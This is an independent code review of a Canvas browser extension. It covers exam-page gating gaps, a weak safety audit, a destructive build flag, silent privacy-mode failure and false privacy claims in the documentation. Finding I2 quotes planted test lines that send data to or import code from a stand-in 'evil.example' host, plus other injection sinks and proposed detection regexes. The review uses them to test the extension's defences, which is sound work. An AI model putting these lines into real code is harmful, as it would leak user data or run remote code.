# Independent review, part 2 (Stage 5, Stage 7A tools and the release documents)

Reviewed: committed code at `893212f` (HEAD) for Stage 5 (layout modes, privacy mode, keys and shortcuts, the search dialog and its course search, back to top, Next due, Quick links, the Layout, Privacy, Shortcuts and Bookmarks panels), the Stage 7A tools (`tools/build.mjs` with `--firefox` and `--zip`, `tools/audit.mjs`, the guards in `src/core/injector.js` and `src/background/domains.js`) and the release documents. Findings from `docs/REVIEW_PART1.md` are not repeated except where Stage 5 or 7A adds something new. The working tree holds uncommitted Stage 6 work (an integrity gate in `src/core/integrity.js`, wired into `shortcuts.js`, `search/ui.js`, `backToTop.js`, `widgets/boot.js` and `core/boot.js`); line numbers below are from HEAD (`git show HEAD:<path>`), and where that work touches a finding I say so.

What I ran: `npm test` on a clean `git archive HEAD` copy in my scratch folder (445 pass, 0 fail; the live working tree has 13 failures from the unfinished Stage 6 work, which I ignored), `node tools/audit.mjs` (0 findings), `node tools/build.mjs --firefox --out <tmp>` and `--zip --dist <tmp>` (both pass), `unzip -t` on both zips (no errors), a Python check of both zipped manifests, a planted violation run of the audit on a temp copy of `src`, and `--out` pointed at the source folder in a throwaway copy. `npm run test:int` was not run, as asked.

## Verdict

Stage 5 is careful where it handles text and links: every search result, bookmark, planner item and Canvas link reaches the page through `textContent`, `createElement` or a checked `href`; `validBookmarkUrl` refuses every scheme but `https:`, user info, backslashes, control characters and protocol relative paths, and both the widget and the dialog check it again before use; course search is two same origin GET requests with digits only course ids; settings import rebuilds shortcut combos through `CO.keys.normalise` and drops unknown and prototype keys; the shortcut listener never reads or stores typed text and skips every editable target. The zips are valid, the Firefox manifest really drops `minimum_chrome_version` and keeps both background keys, and the size budget measures the built folder. The serious problems are: at HEAD the search dialog and every shortcut still work on a New Quizzes assignment page, so a student can search course pages and assignments over an open quiz (the uncommitted Stage 6 gate addresses most of this but is not finished or tested); the safety audit passes with fifteen planted violations of the kinds it exists to catch; `build.mjs --out` deletes whatever folder it is given, including `src`; and privacy mode silently blurs nothing while safe mode is on, even though the popup switch says it is on. The documents repeat "never runs on quiz taking pages" and "nothing leaves your device" in several places, and FIREFOX.md describes a fallback for `sender.documentId` that the code does not have.

## Important

### I1. Search and every page shortcut work over a New Quiz (HEAD)

* Where: `src/core/shortcuts.js:43` to `:46` (`pageAllowed`), `src/search/ui.js:140` to `:141` (`open`), `src/background/lazy.js:36` (SW route check), `src/config/selectors.js:30` to `:33` (routes).
* What is wrong: every Stage 5 gate is the route table plus `data-co-state="on"`. New Quizzes are taken at `/courses/N/assignments/N`, which is route `assignment`, never `neverTouch`, and the injector sets `coState` to `on` there. So on a New Quiz page Ctrl+K (Cmd+K) opens the search dialog over the quiz frame, `CO.api.searchCourse` sends `search_term` queries for the course's assignments and pages, and a result navigates the tab. Alt+F turns on focus mode (hides every menu), Alt+P privacy mode, Alt+E loads the whole widgets module, and the `top` action scrolls. The SW check in `lazy.js` only looks at `neverTouch`, so it injects the search and widgets modules too. Part 1 I1 covered the dark invert and widgets; this is the Stage 5 surface, and it is the worst one, because it is a course content search tool usable during an exam. Back to top is the one Stage 5 feature that already hides when a tool frame is present (`backToTop.js:39` to `:44`).
* Scenario: a student opens a New Quiz assignment, keeps focus on the Canvas page (not inside the quiz frame), presses Ctrl+K and types "lecture 4". Course pages matching that text are listed and open in the tab.
* How confirmed: read `pageAllowed`, `open`, the route table and `lazy.inject` at HEAD; `tests/integration/shortcuts.test.js:172` and `search.test.js` only test classic `/take` paths. The New Quizzes launch markup is Unconfirmed on a real Canvas, as in Part 1.
* Suggested fix: the uncommitted Stage 6 work replaces both checks with `CO.integrity.current(document).suspended`. When that lands, also: close an open dialog (and drop any in flight `runRemote` result) when the gate turns on after open, because a tool frame can be inserted after the page settles; make the SW refuse when the gate says so (it cannot see the DOM, so the content script should send its gate state and the SW should refuse lazy loads for course routes that report a tool frame); and add integration tests that press every default combo and Ctrl+K on an assignment page holding `iframe#tool_content src="about:blank"` and assert no dialog, no settings change and no search request.

### I2. The safety audit passes with fifteen planted violations

* Where: `tools/audit.mjs:168` to `:178` (`scanText` rules), `:20` (`TEXT_EXT`).
* What is wrong: each rule matches one literal spelling. I appended these lines to `widgets/types/clock.js` in a temp copy of `src` and ran `node tools/audit.mjs --src <copy>`; the result was `0 findings`:
  `Function("return 1")`, `(0, eval)("1")`, `window["eval"]("1")`, `el.innerHTML += userText`, `el["innerHTML"] = userText`, `navigator.sendBeacon(...)`, `new Image().src = "https://evil.example/?" + data`, `new XMLHttpRequest()`, `new WebSocket(...)`, `setTimeout("alert(1)", 1)`, `fetch.call(null, ...)`, `iframe.srcdoc = userText`, `document.body.setHTMLUnsafe(userText)`, `range.createContextualFragment(userText)`, `import("https://evil.example/x.js")`. A copy of the same file named `evil.cjs` is not scanned at all, because `TEXT_EXT` lists only js, mjs, css, html, json, md, txt and svg. As a positive control, plain `eval(`, `.innerHTML = y` and `fetch(` were found. `tests/unit/build.test.js:200` separately bans `XMLHttpRequest`, `WebSocket`, `sendBeacon` and `EventSource`, but that runs only under `npm test`, not in the build or the audit, and it misses the rest.
* Scenario: a future change adds `el.innerHTML += item.title` in a widget. `npm run build` and the audit both pass, and `docs/PERMISSIONS.md:102` still says the build checks for this kind of thing.
* How confirmed: the planted run above.
* Suggested fix: add rules for `\bFunction\s*\(`, `\beval\b` not followed by a property name (catches indirect eval), `\[\s*["'](inner|outer)HTML["']\s*\]`, `(inner|outer)HTML\s*\+=`, `srcdoc\s*=`, `setHTMLUnsafe|createContextualFragment|DOMParser`, `XMLHttpRequest|WebSocket|EventSource|sendBeacon`, `\bimport\s*\(`, string first arguments to `setTimeout`/`setInterval`, and `fetch\s*\.(call|apply|bind)`; treat any file under `src` that is not an icon or a listed text type as a finding; and add one planted test per new rule in `tests/unit/audit.test.js`.

### I3. `build.mjs --out` deletes any folder, including the source

* Where: `tools/build.mjs:94` (`rmSync(OUT, { recursive: true, force: true })`), `:276`.
* What is wrong: `--out` is taken as is and removed before copying. Nothing checks that it is not `SRC`, `ROOT`, an ancestor of either, or the home folder.
* Scenario: in a throwaway copy of the repo I ran `node tools/build.mjs --out <copy>/src`. `src` was deleted, then `cpSync` failed with an exception, and `ls src` gave "No such file or directory". In this repository that would also destroy another builder's uncommitted Stage 6 files. A typo such as `--out .` would remove the whole checkout, `.git` included.
* How confirmed: ran it in the copy.
* Suggested fix: resolve `OUT` and refuse (exit 1, delete nothing) when it equals or contains `SRC` or `ROOT`, or when it is not empty and has no `manifest.json` from a previous build; also refuse `--out`, `--dist` or `--src` with a missing value or a value starting with `--`.

### I4. Privacy mode blurs nothing while safe mode is on, while the popup says it is on

* Where: `src/core/themes.js:176` to `:193` (`privacyCss` lives only inside `cssFor`), `src/core/injector.js:328` to `:348` (`refresh` paints CSS and sets `data-co-privacy` only on the apply path), `src/popup/popup.js:42`.
* What is wrong: the privacy blur is part of the theme stylesheet. When safe mode is on, when Easel is switched off (`settings.enabled === false`), or on a host that is not allowed, `refresh` calls `clear()` and no blur rule is ever written. The popup switch reads and writes `settings.privacy.enabled` with no check, so it shows "on". The privacy shortcut does not work either (`pageAllowed` needs `coState === "on"`), and the widget dock note is gone because widgets are torn down, so there is no sign the blur is missing.
* Scenario: a page looked broken earlier, so the student turned on safe mode. Before sharing their screen in class they open the popup and switch Privacy mode on. The switch shows on; their name, avatar and grades stay sharp.
* How confirmed: traced `refresh` for `safe` and `decision.apply === false`; `privacyCss` has no other caller.
* Suggested fix: emit the privacy rules (and only those) in their own sheet that is applied whenever the route is not `neverTouch` and the host is a Canvas host, regardless of safe mode and `enabled`; or, if safe mode must mean "nothing at all", disable the popup's privacy switch while safe mode is on with the text "Privacy mode cannot blur anything while safe mode is on".

## Worth fixing

### W1. Lazy modules cannot load when `sender.documentId` is missing, and FIREFOX.md says the opposite

* Where: `src/background/lazy.js:30` (committed in `893212f`), `docs/FIREFOX.md:47`.
* What is wrong: `inject` throws "No document id" when `sender.documentId` is not a string, and the `executeScript` target uses `documentIds`. FIREFOX.md says "the code falls back to the tab id and address when it is missing". It does not. If Firefox's `MessageSender` has no `documentId`, or its `InjectionTarget` does not accept `documentIds` (my understanding of MDN, Unconfirmed), the Firefox build never loads search, widgets, dark mode, look or back to top. This is in the service worker area the Stage 6 builder owns; I list it because it makes a Stage 7A document false and breaks the Firefox build.
* Scenario: Firefox build, dashboard with widgets on: nothing appears; Ctrl+K does nothing.
* How confirmed: read `lazy.js:26` to `:52`; the Firefox API support is Unconfirmed.
* Suggested fix: when `documentId` is absent, fall back to `{ tabId, frameIds: [0] }` after re checking `sender.url` and the route, as the document says, and add a unit test with a sender that has no `documentId`.

### W2. Key matching falls back to the physical key even when the typed letter is a different valid key

* Where: `src/core/keys.js:96` to `:99` (`matches`), `:106` (`fromEvent` prefers `code`).
* What is wrong: if `event.key` names a letter that is not the combo's key, `matches` still tries `event.code`, so two keys fire one shortcut on any non QWERTY layout. The code fallback is only needed when `event.key` is not a usable key name (Mac Option characters, Shift punctuation). The recorder stores the physical key, so the options page shows a different letter from the one the student pressed.
* Scenario: Dvorak, default `Alt+P`. Alt plus the key labelled L (physical `KeyP`) toggles privacy mode as well as Alt+P. On QWERTZ, a student who binds `Mod+Y` also fires it with Ctrl plus the key labelled Z (physical `KeyY`), so outside a text box Ctrl+Z runs the shortcut and its default is prevented. On AZERTY, pressing Ctrl+A (physical `KeyQ`) in the recorder saves and shows "Ctrl+Q".
* How confirmed: traced `matches` with `{ key: "l", code: "KeyP", altKey: true }`: `byKey` is "L", not equal, then `byCode` is "P", equal, returns true. No test in `tests/unit/keys.test.js` covers a non QWERTY layout.
* Suggested fix: in `matches`, `if (byKey) return byKey.toUpperCase() === want;` and use the code only when `byKey` is null; in `fromEvent`, prefer `keyFromEvent(e)` and fall back to the code. Add tests for Dvorak and AZERTY events.

### W3. Any combo can be bound, including ones the browser reserves or the page needs

* Where: `src/core/keys.js:27` to `:52` (`parse`), `src/options/layoutPanel.js:126` to `:136`.
* What is wrong: there is no list of reserved or harmful combos. `Mod+W`, `Mod+T`, `Mod+N` and `Mod+Shift+T` never reach a page, so the binding silently never works. `Mod+C`, `Mod+A`, `Mod+F`, `Mod+P`, `Mod+R`, `Mod+L` and `Mod+Z` are accepted, and the capture phase listener calls `preventDefault`, so the browser action stops working on every Canvas page outside text boxes. `Alt+Shift+S` (the safe mode command) is accepted and never fires. The conflict check only compares Easel's own five actions.
* Scenario: a student binds Search to Ctrl+C. Selecting a paragraph of a course page and pressing Ctrl+C opens search and copies nothing.
* How confirmed: `parse("Mod+C")` returns a combo and `matches` plus `onKey` (`shortcuts.js:88` to `:96`) prevent the default.
* Suggested fix: refuse, in `parse` or in the recorder, a small list (Mod plus C, V, X, A, Z, Y, F, P, R, L, W, T, N, Tab, and the manifest command), with the message "That combo belongs to the browser"; for stored settings, treat such a value as the default.

### W4. Words typed into search are kept in `storage.session` for the rest of the browser session

* Where: `src/search/ui.js:279` to `:290`, `src/api/canvasApi.js:202` (cache key is `apiCache:` plus the full URL), `:366`, `:371`.
* What is wrong: every term of two or more characters that stays still for 300 ms becomes a cache key (`...assignments?search_term=<term>&per_page=10`) with its results. The 60 second TTL only stops reuse; expired keys are never deleted (Part 1 W7), so each term stays readable by any extension context with session access until the browser closes. This is the one place Stage 5 stores what a student typed. PRIVACY.md does not mention it.
* Scenario: a student searches "counselling appointment" on a shared computer; the term and the matching page titles stay in session storage after the tab closes.
* How confirmed: read `get` and `getClient` (`sessionCache()`).
* Suggested fix: pass `{ cache: memoryCache() }` for search, or skip caching (`ttlMs: 0` with no write) for `searchCourse`, and mention search in PRIVACY.md.

### W5. Privacy blur targets miss grades on pages the feature names (Unconfirmed)

* Where: `src/config/selectors.js:158` to `:159`.
* What is wrong: `privateGrades` covers `#grades_summary .grade`, `.score_holder` and `.assignment_score`. On a Canvas course grades page the running total in the right column (`#student-grades-final`, "Total: 92.5%") sits outside `#grades_summary`; the all courses grades page (`/grades`, table `.course_details`) and the score in the assignment page's submission details are not listed either. The options text admits unknown pages may leak, but the grades page is a known page and the checklist (`TEST_CHECKLIST.md:102`) promises "grades on the grades page are blurred".
* Scenario: privacy mode on, course grades page, screenshot: assignment scores are blurred, the total is not.
* How confirmed: read the selectors; the Canvas markup is from my knowledge of Canvas and Unconfirmed on the author's site.
* Suggested fix: add `#student-grades-final`, `#student-grades-right-content .grade`, `.course_details .percent` and the submission details score to `privateGrades` as unverified entries, and say in the checklist to check the total line.

### W6. The zip test's CRC check cannot fail on older Node

* Where: `tests/unit/build.test.js:104`.
* What is wrong: `assert.equal(zlib.crc32 ? zlib.crc32(data) : crc, crc)` compares the stored CRC with itself when `zlib.crc32` is missing (Node before 20.15 or 22.2). It works on the Node 22.23 here, so it is a latent hole, not a current one.
* Suggested fix: keep a small table CRC in the test file (independent of the build's), or skip the test with a message when `zlib.crc32` is missing.

## Minor

### M1. Remote search results stay listed for queries they do not match

* Where: `src/search/ui.js:232` to `:238`.
* Results for "essay" are shown for any longer query that starts with "essay", whether or not they match it, with no highlight, until the new request returns (300 ms plus the request). Typing "essay zzz" briefly lists every essay assignment. Fix: drop remote items whose `S.score(q, title)` is null. Also `courseId` (`:191`) is read once, so after an in page move to another course the dialog searches the old one; read it per request.

### M2. The search "dark mode" action destroys a schedule

* Where: `src/search/ui.js:130`, `src/search/sources.js:66` to `:71`.
* With `appearance.mode` "schedule", the action is labelled "Turn dark mode on" (even if the schedule has it dark right now) and sets mode to "on"; running it again gives "off". The schedule is lost without a word. Fix: label from the current dark state and toggle between "off" and the previous mode, or hide the action when a schedule is set.

### M3. The shortcut recorder stays armed until the next key anywhere

* Where: `src/options/layoutPanel.js:112` to `:142`.
* After clicking Change, clicking into the Bookmark title box and typing "L" eats the "L" (it is prevented) and shows "Use Ctrl, Alt or an F key". Fix: stop listening on `blur` of the Change button or on any pointerdown outside it.

### M4. Escape anywhere leaves focus mode, also while typing

* Where: `src/core/focusExit.js:54` to `:58`.
* Escape in a text box that Canvas does not handle (for example the course search filter) turns focus mode off. Fix: ignore the key when the target is editable (reuse `CO.shortcuts.isEditable`).

### M5. `targetsFor` ignores `status: "missing"`

* Where: `src/core/themes.js:14` to `:22`.
* `selectors.js` says a missing selector must not be used, and `search/ui.js:98` honours that, but layout, privacy and paint rules would emit one. No Stage 5 rule targets a missing key today (checked all `layoutRules` and `privacy` targets), so this is only a guard. Fix: skip `el.status === "missing"`.

### M6. Back to top can cover the main menu's collapse button (Unconfirmed)

* Where: `src/layout/backToTop.js:16` (`left:12px;bottom:12px`).
* Canvas puts its global nav collapse toggle at the bottom of the left menu. The button is fixed at the bottom left with `z-index:999`. Fix: place it bottom right, or offset by the nav width.

### M7. The build ships any stray file in `src`

* Where: `tools/build.mjs:95`.
* `cpSync(SRC, OUT)` copies everything, so a `.DS_Store`, an editor backup or a test file in `src` goes into the store zip. Fix: an allow list of extensions, or a finding for unknown file types (ties in with I2).

## Document claims that are wrong

1. `src/manifest.json:5`: "No accounts, no tracking, nothing leaves your device." Also Part 1 M5. Besides fonts and feeds, search sends what the student types to their school's Canvas server. Fix: "No accounts, no tracking. Nothing is sent anywhere except to your own Canvas site, unless you add a calendar feed or download a font."
2. `docs/PRIVACY.md:7`: "what your widgets hold (note text, ticked tasks)". What if scores are stored too (Part 1 W5). Fix: "(note text, ticked tasks, What if scores)".
3. `docs/PRIVACY.md:12`: "Canvas data the widgets read is cached for five minutes in the browser's session storage, which empties when the browser closes." Search terms and results are cached as well, and expired entries stay until the browser closes. Fix: "Canvas data the widgets and the search box read, including the words you search for, is kept in the browser's session storage until the browser closes; it is reused for up to five minutes."
4. `docs/PRIVACY.md:16`: "(courses, colours, planner items, assignment groups)". Search also reads the course's assignments and pages. Fix: add "and, when you search, the course's assignments and pages".
5. `docs/PRIVACY.md:16`: "never runs on quiz taking pages." Not true for New Quizzes at HEAD (I1 here, Part 1 I1). Fix after the Stage 6 gate is merged and tested; until then: "never runs on classic quiz taking pages; New Quizzes support is being checked."
6. `docs/PRIVACY.md:20`: "Nothing, unless you switch it on. Only two things can:" Search terms go to the school's Canvas site. Fix: add a first bullet "Words you type in the search box, sent only to your own school's Canvas site to search the course."
7. `docs/PRIVACY.md:25`: "The browser asks for your permission before either one." Not for a calendar feed on an `instructure.com` address (for example a Canvas calendar feed), which the install permission already covers. Fix: "The browser asks first, except for a feed on an instructure.com address, which Easel can already reach."
8. `docs/PERMISSIONS.md:61`: "Larger features (widgets, dark mode, look) load only on pages that need them." The search and layout (back to top) modules are injected the same way. Fix: "(widgets, dark mode, look, search and back to top)".
9. `docs/PERMISSIONS.md:65`: "read the student's own courses, colours, planner and assignment groups". Fix: add "and search the open course's assignments and pages".
10. `docs/PERMISSIONS.md:69`: "so Easel never touches a quiz." New Quizzes run on assignment pages that are not excluded. Fix as in item 5.
11. `docs/PERMISSIONS.md:81`: "Removing the address gives the permission back." Since `ddb3234` it is kept when a calendar feed uses the same site. Fix: append "unless a calendar feed still uses that site".
12. `docs/PERMISSIONS.md:102`: "There is no eval and no new Function, and the build checks for both." The build checks only those two literal spellings; `Function(...)` and indirect eval pass (I2). Fix the audit, or say "the build checks for direct eval( and new Function".
13. `docs/STORE_LISTING.md:3` and `:54`: "(added in Stage 5)" describes Stage 5 features as planned; they are built and committed. Same in `docs/TEST_CHECKLIST.md:11`, `:42`, `:101` and `:107`. Fix: remove the Stage 5 markers.
14. `docs/STORE_LISTING.md:53`, `README.md:36` and `src/popup/popup.html:30`: "Privacy mode blurs names, pictures and grades for screenshots." It blurs nothing in safe mode or when Easel is off (I4), and only the listed parts. Fix: "Privacy mode blurs your name, picture and grades on the pages Easel knows (not while safe mode is on). Check before you share."
15. `docs/STORE_LISTING.md:63`: "Never runs on quiz taking pages". Fix as in item 5.
16. `docs/STORE_LISTING.md:65`: "Nothing leaves your device unless you switch it on: Google font downloads and calendar feed downloads". Fix as in item 6.
17. `docs/STORE_LISTING.md:82`: "Canvas pages and Canvas data are read on the device only; nothing is transmitted". Search terms are transmitted to the school's Canvas. Fix: "nothing is transmitted to the developer or any third party; search words go only to the student's own Canvas site."
18. `README.md:45`: "Never runs on quiz taking pages". Fix as in item 5.
19. `README.md:109`: "Nothing leaves your device unless you switch it on: a Google font download or a calendar feed download". Fix as in item 6.
20. `README.md:88` to `:99` (project layout): lists no `search/` or `layout/` folder. Fix: add `search/  the search dialog and its sources` and `layout/  back to top`.
21. `docs/FIREFOX.md:47`: "`sender.documentId` in messages (the code falls back to the tab id and address when it is missing)." The code throws instead (W1). Fix the code, or say "the code refuses to load modules when it is missing, so lazy features may not work in Firefox".
22. `docs/TEST_CHECKLIST.md:154`: "Add `?easel_safe=1` to a Canvas address | Easel stays off on that page". The parameter turns safe mode on for every page until it is switched off (`injector.js:206`, Part 1 M4). Fix: "Easel turns off on every page until you switch safe mode off again". Also add rows to section 8: "Press Ctrl+K and Alt+F on a New Quiz | Nothing happens" and "Use the shortcuts with a non QWERTY keyboard layout | Only the keys shown in settings work".

## What I checked and found sound

* Links and HTML: `search/ui.js` builds results from text nodes and `<mark>` elements only; `go()` re checks bookmarks and requires a single leading slash, no backslash and the same origin after URL parsing (a tab or newline trick such as `/\t/evil.example` becomes `//evil.example` and fails the origin check); `sources.fromLinks` drops `javascript:` (origin "null"), fragments, backslashes and other origins; `canvasApi.assignmentPath` keeps only same origin paths inside the course; page slugs are limited to `[A-Za-z0-9._~%-]` with no slash, so the worst case is a same origin `..` segment; `bookmarks.js` and `layoutPanel.js` validate before saving and before drawing.
* Import: `validateShortcuts` skips blocked and unknown keys and stores only normalised combos; `validateBookmarks` checks id pattern, duplicates, title and URL, and caps at 50.
* Keystrokes: `shortcuts.js` reads only modifier flags, `key`, `code`, `repeat` and `isComposing`, stores nothing, ignores repeats and IME, and skips inputs, textareas, selects, frames and contenteditable through `composedPath` and the deep active element.
* Leaks: the search dialog's listeners are on elements removed with the host; `focusExit` and `backToTop` remove their document and scroll listeners on hide; the recorder removes its listener; Next due and Quick links return working `destroy` functions; only one `co:teardown` listener is added for search.
* Search concurrency: one request chain at a time, a newer term replaces a waiting one, and a late answer is ignored unless it matches the current input.
* Layout CSS: every Stage 5 rule passes `SAFE_DECLS`, the media query passes `SAFE_MEDIA`, a rule with any missing target is dropped, focus mode always has the core exit button and Escape, and `focusMode` rules come after `minimalNav` so the wrapper margin is correct when both are on.
* Release tools: both zips pass `unzip -t`; the Firefox manifest has no Chrome only key, keeps `background.service_worker` and `background.scripts`, and carries the gecko block; the Chrome zip keeps `minimum_chrome_version`; budgets are measured on the built folder; `background.scripts` is checked against `DEPS`; the `persistAcrossSessions` retry only runs when the error names the option; the injector's style element fallback switches once and clears both paths.

## Not covered

* Integration tests were not run, so nothing above was seen in a browser, and the Firefox build was never loaded in Firefox.
* `docs/PHASE5_REPORT.md`, `docs/STAGE7A_REPORT.md` and the Stage 5 and 7A plans were not checked sentence by sentence.
* `src/widgets/editMode.js` (the dock privacy button) and the Stage 5 parts of `src/popup/popup.js` were only skimmed.
* The uncommitted Stage 6 integrity gate was read only to see which Stage 5 checks it replaces; it was not reviewed.
* Whether Chrome lets a page cancel Alt+F and Alt+E on Windows (the browser menu keys), and how the default Alt combos behave in Firefox, where Alt opens the menu bar, was not checked.
